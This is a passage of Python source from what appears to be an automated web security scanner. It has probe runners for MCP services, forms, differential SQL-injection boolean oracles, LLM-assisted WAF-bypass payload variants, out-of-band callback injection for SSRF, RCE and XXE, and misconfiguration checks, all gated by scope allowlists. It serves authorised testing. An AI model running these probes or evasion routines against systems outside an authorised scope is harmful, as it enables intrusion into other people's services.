        thread = threading.Thread(target=worker_context.run, args=(_worker,), daemon=True)
        thread.start()
        ready.wait(timeout=min(timeout, 10))
        endpoint = endpoint_queue.get_nowait() if not endpoint_queue.empty() else None
        error = holder.get("error")
        if error is not None:
            raise error
        response = holder.get("response")

        def close_controller() -> None:
            stop.set()
            live_response = holder.get("response")
            if live_response is not None:
                try:
                    live_response.close()
                except Exception:
                    pass
            thread.join(timeout=1)

        controller = {
            "stop": stop,
            "ready": message_ready,
            "get_body": lambda: str(holder.get("body", "")),
            "close": close_controller,
        }
        if not endpoint or response is None:
            controller["close"]()
            return "", response, None
        return str(endpoint), response, controller

    @staticmethod
    def _mcp_payload(request_cfg: dict[str, Any]) -> dict[str, Any]:
        payload = request_cfg.get("payload")
        if isinstance(payload, dict):
            return payload
        if isinstance(payload, str) and payload.strip():
            try:
                parsed = json.loads(payload)
                return parsed if isinstance(parsed, dict) else {}
            except Exception:
                return {}
        method_name = str(request_cfg.get("jsonrpc_method", "initialize")).strip() or "initialize"
        return {"jsonrpc": "2.0", "id": 1, "method": method_name, "params": {}}

    def _run_mcp_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        target = str(step.get("target", ""))
        allowlist = self._scope_allowlist(step)
        denial = self._scope_denial(target, allowlist)
        if denial is not None:
            return denial
        timeout = int(step.get("timeout_sec", 60))
        payload = self._mcp_payload(request_cfg)
        session = self._session(target)
        parser = self._load_mcp_parser()
        common_headers = {
            "Accept": "application/json, text/event-stream",
            "Content-Type": "application/json",
        }
        errors: list[str] = []

        # Try SSE-style remote MCP first: GET stream, extract endpoint event, then POST JSON-RPC.
        try:
            endpoint, sse_response, controller = self._open_mcp_sse_transport(target=target, timeout=timeout)
            if sse_response is not None and endpoint and controller is not None:
                try:
                    post_url = urljoin(sse_response.url, endpoint)
                    denial = self._scope_denial(post_url, allowlist)
                    if denial is not None:
                        return denial
                    lease = self._open_request_lease()
                    try:
                        rpc_response = requests.post(
                            post_url,
                            json=payload,
                            headers=common_headers,
                            timeout=timeout,
                            allow_redirects=False,
                            stream=True,
                        )
                        self._consume_bounded_response(rpc_response)
                    finally:
                        self._close_request_lease(lease)
                    rpc_body = str(getattr(rpc_response, "text", "") or "")
                    # Some MCP SSE servers return the JSON-RPC response directly from POST;
                    # waiting for a second copy on the event stream adds a fixed five seconds.
                    if '"jsonrpc"' not in rpc_body:
                        controller["ready"].wait(timeout=min(timeout, 5))
                    sse_body = controller["get_body"]()
                    parse_source = (
                        self._http_like_output(sse_response, body_override=sse_body)
                        if sse_body and '"jsonrpc"' in sse_body
                        else self._http_like_output(rpc_response)
                    )
                    parsed = parser(parse_source, "", step) or {}
                    observations = list(parsed.get("observations", []))
                    observations.extend(
                        [
                            {"type": "service", "value": "mcp_sse", "confidence": 0.92},
                            {"type": "endpoint", "value": sse_response.url, "confidence": 0.88},
                            {"type": "endpoint", "value": post_url, "confidence": 0.9},
                            {"type": "mcp_transport", "value": "sse", "confidence": 0.95},
                        ]
                    )
                    return {
                        "observations": self._dedupe_observations(observations),
                        "stdout": self._http_like_output(sse_response, body_override=sse_body) + "\n\n" + self._http_like_output(rpc_response),
                        "stderr": "",
                        "exit_code": 0 if rpc_response.ok else 1,
                        "runner": "builtin",
                    }
                finally:
                    controller["close"]()
            elif sse_response is not None:
                errors.append("sse endpoint event not found")
        except requests.Timeout:
            errors.append("mcp sse probe timeout")
        except requests.RequestException as exc:
            errors.append(str(exc))

        # Fallback: direct HTTP JSON-RPC POST to the target.
        try:
            rpc_response = self._send_budgeted_request(
                session,
                method="POST",
                url=target,
                params={},
                data=None,
                json_body=payload,
                headers=common_headers,
                timeout=timeout,
            )
        except requests.Timeout:
            errors.append(f"mcp direct probe timeout after {timeout}s")
            return {
                "observations": [],
                "stdout": "",
                "stderr": "; ".join(errors),
                "exit_code": 124,
                "runner": "builtin",
            }
        except requests.RequestException as exc:
            errors.append(str(exc))
            return {
                "observations": [],
                "stdout": "",
                "stderr": "; ".join(errors),
                "exit_code": 1,
                "runner": "builtin",
            }

        parsed = parser(self._http_like_output(rpc_response), "", step) or {}
        observations = list(parsed.get("observations", []))
        observations.append({"type": "mcp_transport", "value": "direct_http_jsonrpc", "confidence": 0.95})
        return {
            "observations": self._dedupe_observations(observations),
            "stdout": self._http_like_output(rpc_response),
            "stderr": "; ".join(errors),
            "exit_code": 0 if rpc_response.ok else 1,
            "runner": "builtin",
        }

    def _resolve_form(self, request_cfg: dict[str, Any], default_target: str) -> dict[str, Any] | None:
        source_url = str(request_cfg.get("source_url", "") or default_target)
        forms = list(self.known_forms.get(source_url, []))
        if not forms:
            for form_list in self.known_forms.values():
                forms.extend(form_list)
        action_hint = str(request_cfg.get("action", "")).strip().lower()
        index = request_cfg.get("form_index")
        if isinstance(index, int) and 0 <= index < len(forms):
            return forms[index]
        if action_hint:
            for form in forms:
                action = str(form.get("action", "")).lower()
                if action_hint in action:
                    return form
        return forms[0] if forms else None

    def _run_form_submit(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        target = str(step.get("target", ""))
        form = self._resolve_form(request_cfg=request_cfg, default_target=target)
        fields = request_cfg.get("fields", {})
        fields = fields if isinstance(fields, dict) else {}
        explicit_action = str(request_cfg.get("action", "") or "").strip()
        if not form and explicit_action and fields:
            form = {
                "action": explicit_action,
                "method": str(request_cfg.get("method", "POST") or "POST").upper(),
                "fields": list(fields.keys()),
                "source_url": str(request_cfg.get("source_url", "") or target),
            }
        if not form:
            return {
                "observations": [],
                "stdout": "",
                "stderr": "no matching known form",
                "exit_code": 2,
                "runner": "builtin",
            }
        action = str(form.get("action", "") or target)
        method = str(request_cfg.get("method") or form.get("method", "GET")).upper()
        if method == "GET" and fields:
            # HTML form actions can inherit the current page's query string. Replace fields
            # being submitted instead of appending duplicate keys on every adaptive pass,
            # while preserving unrelated companion values required by the endpoint.
            parsed_action = urlparse(action)
            submitted_fields = {str(key) for key in fields}
            retained_query = [
                (key, value)
                for key, value in parse_qsl(parsed_action.query, keep_blank_values=True)
                if key not in submitted_fields
            ]
            action = urlunparse(parsed_action._replace(query=urlencode(retained_query, doseq=True)))
        payload = {
            "method": method,
            "url": action,
            "params": fields if method == "GET" else {},
            "data": fields if method != "GET" else {},
            "headers": request_cfg.get("headers", {}),
            "allow_redirects": request_cfg.get("allow_redirects", True),
        }
        synthetic_step = {**step, "tool": "http_request", "params": payload}
        return self.run(synthetic_step, {"runners": {"builtin": {"kind": "http_request"}}})

    def run(self, step: dict, tool: dict) -> dict:
        run_metrics = self._run_metrics.get()
        token = None
        if run_metrics is None:
            run_metrics = {"requests": 0, "response_bytes": 0}
            token = self._run_metrics.set(run_metrics)
        with self._metrics_lock:
            before_requests = run_metrics["requests"]
            before_bytes = run_metrics["response_bytes"]
        try:
            try:
                result = self._run(step, tool)
            except HTTPRequestBudgetExceeded as exc:
                result = {
                    "observations": [],
                    "stdout": "",
                    "stderr": str(exc),
                    "exit_code": 75,
                    "runner": "builtin",
                    "budget_exhausted": True,
                }
        finally:
            if token is not None:
                self._run_metrics.reset(token)
        with self._metrics_lock:
            result["http_requests"] = max(0, run_metrics["requests"] - before_requests)
            result["http_response_bytes"] = max(0, run_metrics["response_bytes"] - before_bytes)
        if result["http_requests"]:
            result["network_request_channels"] = {"builtin_http": result["http_requests"]}
            result["network_accounting"] = "exact"
        return result

    def _run(self, step: dict, tool: dict) -> dict:
        request_cfg = step.get("params", {}) or {}
        builtin_kind = str(tool.get("runners", {}).get("builtin", {}).get("kind", "")).strip()
        if builtin_kind == "mcp_probe":
            return self._run_mcp_probe(step=step, request_cfg=request_cfg)
        if builtin_kind == "differential_probe":
            return self._run_differential_probe(step=step, request_cfg=request_cfg)
        if builtin_kind == "oob_probe":
            return self._run_oob_probe(step=step, request_cfg=request_cfg)
        if builtin_kind == "misconfig_probe":
            return self._run_misconfig_probe(step=step, request_cfg=request_cfg)
        if builtin_kind == "ssti_probe":
            return self._run_ssti_probe(step=step, request_cfg=request_cfg)
        if builtin_kind == "nosqli_probe":
            return self._run_nosqli_probe(step=step, request_cfg=request_cfg)
        if builtin_kind == "authz_probe":
            return self._run_authz_probe(step=step, request_cfg=request_cfg)
        if builtin_kind == "xss_exfil_probe":
            return self._run_xss_exfil_probe(step=step, request_cfg=request_cfg)
        if step.get("tool") == "form_submit":
            return self._run_form_submit(step=step, request_cfg=request_cfg)
        if isinstance(request_cfg.get("sequence"), list):
            return self._run_sequence(step=step, request_cfg=request_cfg)
        timeout = int(step.get("timeout_sec", 60))
        target = str(step.get("target", ""))
        template_id = str(request_cfg.get("template_id", "") or "")
        if template_id:
            try:
                materialized = self._materialize_request_template(template_id)
            except KeyError:
                return {"observations": [], "stdout": "", "stderr": "unknown imported request template", "exit_code": 2, "runner": "builtin"}
            method = str(materialized["method"])
            url = str(materialized["url"])
            params = self._normalize_mapping(materialized.get("params"))
            data = self._normalize_body(materialized.get("data"))
            json_body = materialized.get("json")
            headers = self._normalize_mapping(materialized.get("headers"))
        else:
            method = str(request_cfg.get("method", "GET")).upper()
            url = self._build_url(target, request_cfg)
            params = self._normalize_mapping(request_cfg.get("params"))
            data = self._normalize_body(request_cfg.get("data"))
            json_body = request_cfg.get("json") if isinstance(request_cfg.get("json"), (dict, list)) else None
            headers = self._normalize_mapping(request_cfg.get("headers"))
        allow_redirects = bool(request_cfg.get("allow_redirects", True))
        allowlist = self._scope_allowlist(step)
        session = self._session(url)

        if template_id:
            refresh_denial = self._refresh_template_csrf(
                template_id,
                session=session,
                timeout=timeout,
                allowlist=allowlist,
            )
            if refresh_denial is not None:
                return refresh_denial
            materialized = self._materialize_request_template(template_id)
            method = str(materialized["method"])
            url = str(materialized["url"])
            params = self._normalize_mapping(materialized.get("params"))
            data = self._normalize_body(materialized.get("data"))
            json_body = materialized.get("json")
            headers = self._normalize_mapping(materialized.get("headers"))

        try:
            response, denial = self._request_with_scope(
                session,
                method=method,
                url=url,
                params=params,
                data=data,
                json_body=json_body,
                headers=headers,
                timeout=timeout,
                allow_redirects=allow_redirects,
                allowlist=allowlist,
            )
            if denial is not None:
                return denial
            if response is None:
                raise requests.RequestException("http request did not return a response")
        except requests.Timeout:
            return {
                "observations": [],
                "stdout": "",
                "stderr": f"http timeout after {timeout}s",
                "exit_code": 124,
                "runner": "builtin",
            }
        except requests.RequestException as exc:
            return {
                "observations": [],
                "stdout": "",
                "stderr": str(exc),
                "exit_code": 1,
                "runner": "builtin",
            }

        observations = self._extract_observations(target=target, request_cfg=request_cfg, response=response, packs=step.get("signal_packs"))
        title = next((item["value"][6:] for item in observations if item.get("type") == "service" and str(item.get("value", "")).startswith("title:")), "")
        stdout_lines = [
            f"URL: {response.url}",
            f"Status: {response.status_code}",
        ]
        if title:
            stdout_lines.append(f"Title: {title}")
        stdout_lines.append("Body:")
        stdout_lines.append(self._response_text(response)[:2000])
        return {
            "observations": observations,
            "stdout": "\n".join(stdout_lines),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
            "poc_evidence": {
                "request_url": str(response.url),
                "status": int(response.status_code),
                "response_length": len(self._response_text(response)),
                "response_sha256": hashlib.sha256(self._response_text(response).encode("utf-8", errors="replace")).hexdigest(),
                "response_headers": dict(response.headers),
            },
        }

    def _run_sequence(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        target = str(step.get("target", ""))
        timeout = int(step.get("timeout_sec", 60))
        base_url = self._build_url(target, {"method": "GET", "path": "/"})
        session = self._session(base_url)
        allowlist = self._scope_allowlist(step)
        observations: list[dict[str, Any]] = []
        stdout_chunks: list[str] = []
        sequence_items = [item for item in request_cfg.get("sequence", [])[:10] if isinstance(item, dict)]
        for item in sequence_items:
            denial = self._scope_denial(self._build_url(target, item), allowlist)
            if denial is not None:
                return denial
        for item in sequence_items:
            method = str(item.get("method", "GET")).upper()
            url = self._build_url(target, item)
            try:
                response, denial = self._request_with_scope(
                    session,
                    method=method,
                    url=url,
                    params=self._normalize_mapping(item.get("params")),
                    data=self._normalize_body(item.get("data")),
                    json_body=item.get("json") if isinstance(item.get("json"), dict) else None,
                    headers=self._normalize_mapping(item.get("headers")),
                    timeout=timeout,
                    allow_redirects=bool(item.get("allow_redirects", True)),
                    allowlist=allowlist,
                )
                if denial is not None:
                    return denial
                if response is None:
                    raise requests.RequestException("http sequence step did not return a response")
            except requests.Timeout:
                return {"observations": observations, "stdout": "\n\n".join(stdout_chunks), "stderr": f"http sequence timeout after {timeout}s", "exit_code": 124, "runner": "builtin"}
            except requests.RequestException as exc:
                return {"observations": observations, "stdout": "\n\n".join(stdout_chunks), "stderr": str(exc), "exit_code": 1, "runner": "builtin"}
            observations.extend(self._extract_observations(target=target, request_cfg=item, response=response, packs=step.get("signal_packs")))
            stdout_chunks.append(self._http_like_output(response))
        return {
            "observations": self._dedupe_observations(observations),
            "stdout": "\n\n".join(stdout_chunks),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
        }

    @staticmethod
    def _diff_findings_to_observations(findings: list[dict[str, Any]]) -> list[dict[str, Any]]:
        """Collapse differential findings to one observation per vuln class (highest tier)."""
        rank = {"suspected": 0, "likely": 1, "confirmed": 2}
        best: dict[str, dict[str, Any]] = {}
        for finding in findings:
            vuln_class = str(finding.get("vuln_class", ""))
            if not vuln_class:
                continue
            current = best.get(vuln_class)
            key = (rank.get(str(finding.get("status", "")), 0), float(finding.get("confidence", 0.0)))
            if current is None or key > current["_key"]:
                best[vuln_class] = {**finding, "_key": key}
        observations: list[dict[str, Any]] = []
        for vuln_class, finding in best.items():
            observation = {
                "type": "diff_finding",
                "value": vuln_class,
                "confidence": float(finding.get("confidence", 0.0)),
                "status": str(finding.get("status", "")),
                "rationale": str(finding.get("rationale", "")),
                "signals": list(finding.get("signals", []) or []),
            }
            if isinstance(finding.get("proof"), dict):
                observation["proof"] = dict(finding["proof"])
            observations.append(observation)
        return observations

    def _run_differential_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        """Active differential probe: send a benign baseline and one or more crafted requests,
        then score the response differences with the deterministic diff engine.

        params: ``param`` (name to inject), ``location`` (query|data), ``baseline_value``,
        ``payloads`` (list of crafted values), optional ``boolean`` ({true, false}) oracle,
        optional ``marker`` for reflection detection, ``method``.
        """
        target = str(step.get("target", ""))
        timeout = int(step.get("timeout_sec", 60))
        template_id = str(request_cfg.get("template_id", "") or "")
        method = str(request_cfg.get("method", "GET")).upper()
        param = str(request_cfg.get("param", "") or "")
        location = str(request_cfg.get("location", "query")).lower()
        param_path = list(request_cfg.get("param_path", []) or [param])
        if template_id:
            try:
                baseline_value = self._template_baseline(template_id, location, param_path)
                materialized_baseline = self._materialize_request_template(template_id)
            except (KeyError, TypeError, ValueError):
                return {"observations": [], "stdout": "", "stderr": "invalid imported request probe point", "exit_code": 2, "runner": "builtin"}
            method = str(materialized_baseline["method"])
        else:
            baseline_value = str(request_cfg.get("baseline_value", "1"))
        payloads = [str(p) for p in (request_cfg.get("payloads", []) or [])][:8]
        marker = request_cfg.get("marker")
        marker = str(marker) if marker else None
        url = str(materialized_baseline["url"]) if template_id else self._build_url(target, request_cfg)
        allowlist = self._scope_allowlist(step)

        denial = self._scope_denial(url, allowlist)
        if denial is not None:
            return denial

        # Replace only the query field under test. Retain companion fields already present
        # in the endpoint (for example ``Submit=Submit``), because some applications do not
        # execute the vulnerable branch without them. This also prevents duplicate target
        # keys when the discovered URL already contains a baseline value.
        if not template_id and param and location == "query":
            url = self._without_query_fields(url, {param})
        session = self._session(url)

        if template_id:
            refresh_denial = self._refresh_template_csrf(
                template_id,
                session=session,
                timeout=timeout,
                allowlist=allowlist,
            )
            if refresh_denial is not None:
                return refresh_denial

        def send(value: str) -> tuple[requests.Response | None, dict | None, float]:
            params: dict[str, Any] = {}
            data: Any = None
            json_body: Any = None
            headers: dict[str, Any] = {}
            request_method = method
            request_url = url
            if template_id:
                try:
                    materialized = self._materialize_request_template(
                        template_id,
                        location=location,
                        path=param_path,
                        value=value,
                    )
                except (KeyError, TypeError, ValueError):
                    return None, {"error": "could not mutate imported request template"}, 0.0
                request_method = str(materialized["method"])
                request_url = str(materialized["url"])
                params = self._normalize_mapping(materialized.get("params"))
                data = self._normalize_body(materialized.get("data"))
                json_body = materialized.get("json")
                headers = self._normalize_mapping(materialized.get("headers"))
            elif param:
                if location == "data":
                    data = {param: value}
                else:
                    params = {param: value}
            start = time.perf_counter()
            try:
                response, denial = self._request_with_scope(
                    session,
                    method=request_method,
                    url=request_url,
                    params=params,
                    data=data,
                    json_body=json_body,
                    headers=headers,
                    timeout=timeout,
                    allow_redirects=True,
                    allowlist=allowlist,
                )
            except (requests.Timeout, requests.RequestException) as exc:
                return None, {"error": str(exc)}, (time.perf_counter() - start) * 1000.0
            return response, denial, (time.perf_counter() - start) * 1000.0

        base_resp, base_denial, base_ms = send(baseline_value)
        if base_denial is not None and "stderr" in base_denial:
            return base_denial
        if base_resp is None:
            return {"observations": [], "stdout": "", "stderr": "baseline request failed", "exit_code": 1, "runner": "builtin"}
        baseline = ResponseSnapshot(status=base_resp.status_code, body=self._response_text(base_resp), headers=dict(base_resp.headers), elapsed_ms=base_ms)

        def proof_snapshot(snapshot: ResponseSnapshot) -> dict[str, Any]:
            content_type = snapshot.headers.get("Content-Type", snapshot.headers.get("content-type", ""))
            canonical = canonical_body(snapshot.body, content_type)
            return {
                "status": snapshot.status,
                "length": snapshot.length,
                "elapsed_ms": round(snapshot.elapsed_ms, 3),
                "body_sha256": hashlib.sha256(snapshot.body.encode("utf-8", errors="replace")).hexdigest(),
                "canonical_sha256": canonical.sha256,
                "canonical_kind": canonical.kind,
                "volatile_paths": list(canonical.volatile_paths),
            }

        poc_evidence: dict[str, Any] = {"baseline": proof_snapshot(baseline), "tests": []}

        findings: list[dict[str, Any]] = []
        blocked_payloads: list[str] = []
        adaptive_sql_text: list[str] = []
        stdout_lines = [f"baseline {param}={baseline_value!r} -> {baseline.status} ({base_ms:.0f}ms, {baseline.length}b)"]
        for payload in payloads:
            resp, denial, ms = send(payload)
            if denial is not None and "stderr" in denial:
                return denial
            if resp is None:
                stdout_lines.append(f"test {param}={payload!r} -> (no response)")
                continue
            test = ResponseSnapshot(status=resp.status_code, body=self._response_text(resp), headers=dict(resp.headers), elapsed_ms=ms)
            if len(adaptive_sql_text) < 4:
                adaptive_sql_text.append(test.body[:4000])
            pair = diff_signals(baseline, test, marker=marker)
            findings.extend(pair)
            poc_evidence["tests"].append(
                {"payload": payload, "response": proof_snapshot(test), "finding_classes": [item["vuln_class"] for item in pair]}
            )
            if not pair and waf_escalator.looks_blocked(test.status, test.body):
                blocked_payloads.append(payload)
            stdout_lines.append(f"test {param}={payload!r} -> {test.status} ({ms:.0f}ms, {test.length}b) diff={[f['vuln_class'] for f in pair]}")

        # WAF-bypass escalation: if a payload was blocked and produced no finding, propose
        # filter-evasion variants (LLM or heuristic) and re-score them with the diff engine.
        if request_cfg.get("waf_escalate") and blocked_payloads and not findings:
            for blocked in blocked_payloads[:2]:
                for variant in waf_escalator.bypass_payloads(blocked, llm=self.llm):
                    resp, denial, ms = send(variant)
                    if denial is not None and "stderr" in denial:
                        return denial
                    if resp is None:
                        continue
                    test = ResponseSnapshot(status=resp.status_code, body=self._response_text(resp), headers=dict(resp.headers), elapsed_ms=ms)
                    pair = diff_signals(baseline, test, marker=marker)
                    if pair:
                        findings.extend(pair)
                        stdout_lines.append(f"waf-bypass {param}={variant!r} -> {test.status} landed {[f['vuln_class'] for f in pair]}")
                        break

        boolean = request_cfg.get("boolean")
        if isinstance(boolean, dict) and boolean.get("true") is not None and boolean.get("false") is not None:
            true_resp, d_true, _ = send(str(boolean["true"]))
            false_resp, d_false, _ = send(str(boolean["false"]))
            if true_resp is not None and false_resp is not None and d_true is None and d_false is None:
                true_snap = ResponseSnapshot(status=true_resp.status_code, body=self._response_text(true_resp), headers=dict(true_resp.headers))
                false_snap = ResponseSnapshot(status=false_resp.status_code, body=self._response_text(false_resp), headers=dict(false_resp.headers))
                oracle = boolean_oracle(baseline, true_snap, false_snap)
                proof_input = {
                    "mode": "baseline",
                    "baseline_value": baseline_value,
                    "true": str(boolean["true"]),
                    "false": str(boolean["false"]),
                }
                if isinstance(request_cfg.get("boolean_lineage"), dict):
                    proof_input["lineage"] = dict(request_cfg["boolean_lineage"])
                for finding in oracle:
                    finding["proof"] = proof_input
                findings.extend(oracle)
                poc_evidence["boolean_oracle"] = {
                    "input": proof_input,
                    "true": {"payload": str(boolean["true"]), "response": proof_snapshot(true_snap)},
                    "false": {"payload": str(boolean["false"]), "response": proof_snapshot(false_snap)},
                    "finding_classes": [item["vuln_class"] for item in oracle],
                }
                stdout_lines.append(f"boolean oracle -> {[f['vuln_class'] for f in oracle]}")

        configured_variants = request_cfg.get("boolean_variants", [])
        configured_variants = configured_variants if isinstance(configured_variants, list) else []
        try:
            max_sql_variants = max(1, min(int(request_cfg.get("max_sql_variants", 6) or 6), 8))
        except (TypeError, ValueError):
            max_sql_variants = 6
        boolean_variants: list[dict[str, Any]] = []
        if request_cfg.get("adaptive_sql"):
            boolean_variants.extend(
                sql_payloads.generate_boolean_pairs(
                    baseline_value,
                    observed_text="\n".join(adaptive_sql_text),
                    limit=max_sql_variants,
                )
            )
        boolean_variants.extend(item for item in configured_variants if isinstance(item, dict))
        deduped_variants: list[dict[str, Any]] = []
        seen_variant_pairs: set[tuple[str, str]] = set()
        for variant in boolean_variants:
            true_value = str(variant.get("true", "") or "")
            false_value = str(variant.get("false", "") or "")
            key = (true_value, false_value)
            if key in seen_variant_pairs or not sql_payloads.is_safe_boolean_pair(true_value, false_value):
                continue
            seen_variant_pairs.add(key)
            deduped_variants.append(variant)
            if len(deduped_variants) >= max_sql_variants:
                break
        boolean_variants = deduped_variants
        if isinstance(boolean_variants, list) and not any(
            finding.get("vuln_class") == "BooleanInjection" for finding in findings
        ):
            for variant in boolean_variants[:max_sql_variants]:
                if not isinstance(variant, dict):
                    continue
                true_value = variant.get("true")
                false_value = variant.get("false")
                if true_value is None or false_value is None or variant.get("mode") != "paired":
                    if true_value is None or false_value is None or variant.get("mode") != "baseline":
                        continue
                    true_resp, d_true, _ = send(str(true_value))
                    false_resp, d_false, _ = send(str(false_value))
                    if true_resp is None or false_resp is None or d_true is not None or d_false is not None:
                        continue
                    oracle = boolean_oracle(
                        baseline,
                        ResponseSnapshot(status=true_resp.status_code, body=self._response_text(true_resp), headers=dict(true_resp.headers)),
                        ResponseSnapshot(status=false_resp.status_code, body=self._response_text(false_resp), headers=dict(false_resp.headers)),
                    )
                    proof_input = {
                        "mode": "baseline",
                        "baseline_value": baseline_value,
                        "true": str(true_value),
                        "false": str(false_value),
                    }
                    if isinstance(variant.get("lineage"), dict):
                        proof_input["lineage"] = dict(variant["lineage"])
                    for finding in oracle:
                        finding["proof"] = proof_input
                    stdout_lines.append(
                        f"baseline boolean variant -> {[finding['vuln_class'] for finding in oracle]}"
                    )
                    if oracle:
                        poc_evidence["selected_boolean_oracle"] = {
                            "input": proof_input,
                            "finding_classes": [finding["vuln_class"] for finding in oracle],
                        }
                        findings.extend(oracle)
                        break
                    continue
                responses = [send(str(value))[0] for value in (true_value, false_value, true_value, false_value)]
                if any(response is None for response in responses):
                    continue
                snapshots = [
                    ResponseSnapshot(status=response.status_code, body=self._response_text(response), headers=dict(response.headers))
                    for response in responses
                    if response is not None
                ]
                oracle = paired_boolean_oracle(*snapshots)
                proof_input = {
                    "mode": "paired",
                    "baseline_value": baseline_value,
                    "true": str(true_value),
                    "false": str(false_value),
                }
                if isinstance(variant.get("lineage"), dict):
                    proof_input["lineage"] = dict(variant["lineage"])
                for finding in oracle:
                    finding["proof"] = proof_input
                stdout_lines.append(
                    f"paired boolean oracle -> {[finding['vuln_class'] for finding in oracle]}"
                )
                if oracle:
                    poc_evidence["selected_boolean_oracle"] = {
                        "input": proof_input,
                        "true_responses": [proof_snapshot(snapshots[0]), proof_snapshot(snapshots[2])],
                        "false_responses": [proof_snapshot(snapshots[1]), proof_snapshot(snapshots[3])],
                        "finding_classes": [finding["vuln_class"] for finding in oracle],
                    }
                    findings.extend(oracle)
                    break

        observations = self._diff_findings_to_observations(findings)
        return {
            "observations": observations,
            "stdout": "\n".join(stdout_lines),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
            "poc_evidence": poc_evidence,
        }

    def _run_oob_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        """Out-of-band probe: inject callback URLs (SSRF/RCE/SQLi/XXE) carrying a unique token
        into a parameter and fire them at the target. No verdict is drawn from the response —
        the response is silent for blind bugs. Instead each sent token is recorded as an
        ``oob_probe`` observation; the orchestrator correlates it against listener callbacks
        at finalize to confirm the finding.

        params: ``param``, ``location`` (query|data), ``baseline_value``, ``families``
        (list of ssrf|rce|sqli|xxe). ``oob_base_url`` is injected per-step by the executor.
        """
        base_url = str(step.get("oob_base_url", "") or "").rstrip("/")
        if not base_url:
            return {"observations": [], "stdout": "oob probe skipped: no collaborator listener", "stderr": "", "exit_code": 0, "runner": "builtin"}

        target = str(step.get("target", ""))
        timeout = int(step.get("timeout_sec", 60))
        template_id = str(request_cfg.get("template_id", "") or "")
        method = str(request_cfg.get("method", "GET")).upper()
        param = str(request_cfg.get("param", "") or "")
        location = str(request_cfg.get("location", "query")).lower()
        param_path = list(request_cfg.get("param_path", []) or [param])
        if template_id:
            try:
                base_value = self._template_baseline(template_id, location, param_path)
                materialized_baseline = self._materialize_request_template(template_id)
            except (KeyError, TypeError, ValueError):
                return {"observations": [], "stdout": "", "stderr": "invalid imported request OOB point", "exit_code": 2, "runner": "builtin"}
            method = str(materialized_baseline["method"])
        else:
            base_value = str(request_cfg.get("baseline_value", "1"))
        families = [str(f).lower() for f in (request_cfg.get("families", []) or [])][:4]
        url = str(materialized_baseline["url"]) if template_id else self._build_url(target, request_cfg)
        allowlist = self._scope_allowlist(step)

        denial = self._scope_denial(url, allowlist)
        if denial is not None:
            return denial
        if not template_id and param and location == "query":
            url = self._without_query_fields(url, {param})
        session = self._session(url)
        if template_id:
            refresh_denial = self._refresh_template_csrf(
                template_id,
                session=session,
                timeout=timeout,
                allowlist=allowlist,
            )
            if refresh_denial is not None:
                return refresh_denial

        observations: list[dict[str, Any]] = []
        stdout_lines: list[str] = [f"oob collaborator {base_url} target {url} param={param!r}"]
        for family in families:
            token = secrets.token_hex(8)
            callback_url = f"{base_url}/oob/{family}/{token}"
            value = family_payload(family, base_value, callback_url)
            if value is None:
                continue
            params: dict[str, Any] = {}
            data: Any = None
            json_body: Any = None
            headers: dict[str, Any] = {}
            request_method = method
            request_url = url
            if template_id:
                try:
                    materialized = self._materialize_request_template(
                        template_id,
                        location=location,
                        path=param_path,
                        value=value,
                    )
                except (KeyError, TypeError, ValueError):
                    continue
                request_method = str(materialized["method"])
                request_url = str(materialized["url"])
                params = self._normalize_mapping(materialized.get("params"))
                data = self._normalize_body(materialized.get("data"))
                json_body = materialized.get("json")
                headers = self._normalize_mapping(materialized.get("headers"))
            elif param:
                if location == "data":
                    data = {param: value}
                else:
                    params = {param: value}
            denial = None
            try:
                # Do NOT follow redirects: an open redirect to our callback URL would otherwise
                # make our own client hit the listener, faking an SSRF callback. Only a genuine
                # server-side fetch (real SSRF/XXE/RCE) should reach the collaborator.
                _, denial = self._request_with_scope(
                    session,
                    method=request_method,
                    url=request_url,
                    params=params,
                    data=data,
                    json_body=json_body,
                    headers=headers,
                    timeout=timeout,
                    allow_redirects=False,
                    allowlist=allowlist,
                )
            except (requests.Timeout, requests.RequestException) as exc:
                # Still record the probe: a callback can arrive even if our socket errored.
                stdout_lines.append(f"{family}: send failed ({exc})")
            if denial is not None and "stderr" in denial:
                return denial
            observations.append(
                {
                    "type": "oob_probe",
                    "value": f"{family}:{param}",
                    "token": token,
                    "family": family,
                    "param": param,
                    "callback_url": callback_url,
                }
            )
            stdout_lines.append(f"{family}: injected token {token} via {param}")

        return {
            "observations": observations,
            "stdout": "\n".join(stdout_lines),
            "stderr": "",
            "exit_code": 0,
            "runner": "builtin",
        }

    def _run_misconfig_probe(self, step: dict, request_cfg: dict[str, Any]) -> dict:
        """Deterministic header/redirect misconfiguration probe.

        Runs (by default) three zero-false-positive checks by reading a specific response
        signal: Open Redirect (Location -> off-site marker), CORS (reflected Origin), and
        CRLF/header injection (injected header appears in the response). No body diffing.

        params: ``param``, ``location`` (query|data), ``baseline_value``, ``method``,
        optional ``checks`` (subset of open_redirect|cors|crlf).
        """
        target = str(step.get("target", ""))
        timeout = int(step.get("timeout_sec", 60))
        method = str(request_cfg.get("method", "GET")).upper()
        param = str(request_cfg.get("param", "") or "")
        location = str(request_cfg.get("location", "query")).lower()
        base_value = str(request_cfg.get("baseline_value", "1"))
        checks = [str(c).lower() for c in (request_cfg.get("checks") or ["open_redirect", "cors", "crlf", "host_header"])]
        url = self._build_url(target, request_cfg)
        allowlist = self._scope_allowlist(step)

        denial = self._scope_denial(url, allowlist)
        if denial is not None:
            return denial
        if param and location == "query":
            url = self._without_query_fields(url, {param})
        session = self._session(url)

        def send(value: str | None, extra_headers: dict[str, str], allow_redirects: bool):
            params: dict[str, Any] = {}
            data: Any = None
            if value is not None and param:
                if location == "data":
                    data = {param: value}
                else:
                    params = {param: value}
            try:
                return self._request_with_scope(
                    session,
                    method=method,
                    url=url,
                    params=params,
                    data=data,
                    json_body=None,
                    headers=extra_headers,
                    timeout=timeout,
                    allow_redirects=allow_redirects,
                    allowlist=allowlist,
                )
            except (requests.Timeout, requests.RequestException) as exc:
                return None, {"error": str(exc)}

        findings: list[dict[str, Any]] = []
        stdout_lines: list[str] = [f"misconfig probe target {url} param={param!r} checks={checks}"]

        if "open_redirect" in checks and param:
